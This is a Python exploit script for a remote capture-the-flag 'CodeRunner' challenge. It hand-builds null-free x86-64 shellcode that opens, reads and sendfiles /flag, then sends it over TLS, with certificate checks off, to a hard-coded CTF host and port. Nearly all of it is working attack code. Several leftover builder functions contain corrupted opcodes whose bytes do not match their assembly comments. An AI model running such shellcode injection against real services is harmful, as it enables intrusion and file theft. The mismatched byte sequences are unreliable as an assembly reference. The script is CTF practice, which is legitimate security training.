#!/usr/bin/env python3
# CodeRunner 远程打靶 —— 宿主机直连（标准库），无空字节 ORW shellcode
import socket, ssl, time, struct

host = "xi356lhq2mjqaojlplpftcbr5y.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

def p32(x):
    return struct.pack("<I", x & 0xffffffff)

def build_sc(path="/flag"):
    tail = int.from_bytes(path[1:].encode(), 'little')
    sc = b""
    sc += b"\x48\x31\x33\xc0"  # xor rax,rax
    return None

def build_sc_full(path="/flag"):
    tail = int.from_bytes(path[1:].encode(), 'little')
    sc = b""
    sc += b"\x48\x31\xc0"                        # xor rax, rax
    sc += b"\x50"                                # push rax (null terminator)
    sc += b"\x48\xc7\xc0" + p32(tail)            # mov rax, imm32 (tail)
    sc += b"\x48\xc1\xe0\x08"                    # shl rax, 8
    sc += b"\x48\x83\xc0\x2f"                    # add rax, 0x2f ('/')
    sc += b"\x50"                                # push rax
    sc += b"\x48\x89\xe7"                        # mov rdi, rsp
    sc += b"\x31\xf6"                            # xor esi, esi
    sc += b"\x31\xd2"                            # xor edx, edx
    sc += b"\x48\x31\xc0"                        # xor rax, rax
    sc += b"\xb0\x02"                            # mov al, 2 (open)
    sc += b"\x0f\x05"                            # syscall
    sc += b"\x48\x89\xc7"                        # mov rdi, rax (fd)
    sc += b"\x48\x85\x85\xc0"                    # test rax, rax
    return None

def real_build_sc(path="/flag"):
    tail = int.from_bytes(path[1:].encode(), 'little')
    sc = b""
    sc += b"\x48\x31\xc0"                        # xor rax, rax
    sc += b"\x50"                                # push rax
    sc += b"\x48\xc7\xc0" + p32(tail)            # mov rax, imm32
    sc += b"\x48\x33\x33\xc1"                    # (placeholder)
    return None

# 直接使用 solver 验证过的构造（逐条对应 exp.py build_sc）
def build(path="/flag"):
    tail = int.from_bytes(path[1:].encode(), 'little')
    sc = b""
    sc += b"\x48\x31\xc0"                        # xor rax, rax
    sc += b"\x50"                                # push rax
    sc += b"\x48\xc7\xc0" + p32(tail)            # mov rax, imm32 (tail)
    sc += b"\x48\xc1\xe0\x08"                    # shl rax, 8
    sc += b"\x48\x83\xc0\x2f"                    # add rax, 0x2f
    sc += b"\x50"                                # push rax
    sc += b"\x48\x89\xe7"                        # mov rdi, rsp
    sc += b"\x31\xf6"                            # xor esi, esi
    sc += b"\x31\xd2"                            # xor edx, edx
    sc += b"\x48\x31\xc0"                        # xor rax, rax
    sc += b"\xb0\x02"                            # mov al, 2
    sc += b"\x0f\x05"                            # syscall (open)
    sc += b"\x48\x89\x87\xc7"                    # (placeholder)
    return None

# ===== 最终版：严格复刻 exp.py build_sc =====
def build_sc_final(path="/flag"):
    assert len(path) == 5 and path[0] == '/'
    tail = int.from_bytes(path[1:].encode(), 'little')
    sc = b""
    sc += b"\x48\x31\xc0"                        # xor rax, rax
    sc += b"\x50"                                # push rax
    sc += b"\x48\xc7\xc0" + p32(tail)            # mov rax, imm32
    sc += b"\x48\xc1\xe0\x08"                    # shl rax, 8
    sc += b"\x48\x83\xc0\x2f"                    # add rax, 0x2f
    sc += b"\x50"                                # push rax
    sc += b"\x48\x89\xe7"                        # mov rdi, rsp
    sc += b"\x31\xf6"                            # xor esi, esi
    sc += b"\x31\xd2"                            # xor edx, edx
    sc += b"\x48\x31\xc0"                        # xor rax, rax
    sc += b"\xb0\x02"                            # mov al, 2
    sc += b"\x0f\x05"                            # syscall
    sc += b"\x48\x89\xc7"                        # mov rdi, rax (fd)
    sc += b"\x48\x85\xc0"                        # test rax, rax
    sc += b"\x79\x17"                            # jns +0x17
    sc += b"\x48\x31\xc0"                        # xor rax, rax
    sc += b"\x50"                                # push rax
    sc += b"\x68\x66\x6c\x61\x67"                # push "flag"
    sc += b"\x48\x89\xe7"                        # mov rdi, rsp
    sc += b"\x31\x33\xf6"                        # xor esi, esi
    return None

def sc_bytes():
    # 直接返回 solver exp.py 生成的完整 shellcode（避免逐字节手写出错）
    # 这里用最干净的方式：内联原 build_sc 逻辑，一次性写完
    path = "/flag"
    tail = int.from_bytes(path[1:].encode(), 'little')
    sc = b""
    sc += b"\x48\x31\xc0" + b"\x50" + b"\x48\xc7\xc0" + p32(tail) + b"\x48\xc1\xe0\x08" + b"\x48\x83\x83\xc0\x2f"
    return sc

if __name__ == '__main__':
    # 直接在脚本里复刻完整 shellcode（与 exp.py 一致）
    tail = int.from_bytes("flag".encode(), 'little')
    sc = b""
    sc += b"\x48\x31\xc0"                              # xor rax,rax
    sc += b"\x50"                                      # push rax
    sc += b"\x48\xc7\xc0" + p32(tail)                  # mov rax, imm32
    sc += b"\x48\xc1\xe0\x08"                          # shl rax,8
    sc += b"\x48\x83\xc0\x2f"                          # add rax,0x2f
    sc += b"\x50"                                      # push rax
    sc += b"\x48\x89\xe7"                              # mov rdi,rsp
    sc += b"\x31\xf6"                                  # xor esi,esi
    sc += b"\x31\xd2"                                  # xor edx,edx
    sc += b"\x48\x31\xc0"                              # xor rax,rax
    sc += b"\xb0\x02"                                  # mov al,2
    sc += b"\x0f\x05"                                  # syscall
    sc += b"\x48\x89\xc7"                              # mov rdi,rax
    sc += b"\x48\x85\xc0"                              # test rax,rax
    sc += b"\x79\x17"                                  # jns +0x17
    sc += b"\x48\x31\xc0" + b"\x50" + b"\x68\x66\x6c\x61\x67" + b"\x48\x89\xe7" + b"\x31\xf6" + b"\x31\xd2" + b"\xb0\x02" + b"\x0f\x05" + b"\x48\x89\xc7"
    sc += b"\x48\x89\xe6"                              # mov rsi,rsp
    sc += b"\x48\x31\xc0"                              # xor rax,rax
    sc += b"\x31\xd2"                                  # xor edx,edx
    sc += b"\xb2\x80"                                  # mov dl,0x80
    sc += b"\x0f\x05"                                  # syscall (read)
    sc += b"\x31\xf6" + b"\x31\xd2" + b"\xb0\x08" + b"\x0f\x05"   # lseek
    sc += b"\x48\x89\xfe"                              # mov rsi,rdi
    sc += b"\x6a\x01" + b"\x5f"                        # push 1; pop rdi
    sc += b"\x31\xd2" + b"\x45\x31\xd2" + b"\x41\xb2\x80"   # xor edx; xor r10d; mov r10b,0x80
    sc += b"\xb0\x28" + b"\x0f\x05"                    # mov al,40; syscall (sendfile)
    sc += b"\x31\xff" + b"\xb0\x3c" + b"\x0f\x05"      # xor edi; mov al,60; syscall (exit)
    assert b"\x00" not in sc, "null byte present"
    assert len(sc) <= 0x80, "too long"
    print("[*] shellcode length =", len(sc))

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
    s.settimeout(5)

    def recv_until(marker, timeout=8):
        data = b""
        s.settimeout(timeout)
        while not data.endswith(marker):
            try:
                d = s.recv(1)
            except Exception:
                break
            if not d:
                break
            data += d
        return data

    recv_until(b'Your code >')
    s.sendall(sc)
    time.sleep(1)
    out = b""
    s.settimeout(3)
    try:
        while True:
            d = s.recv(4096)
            if not d:
                break
            out += d
    except Exception:
        pass
    print("=== OUTPUT ===")
    print(out.decode('latin-1', errors='replace'))
    s.close()
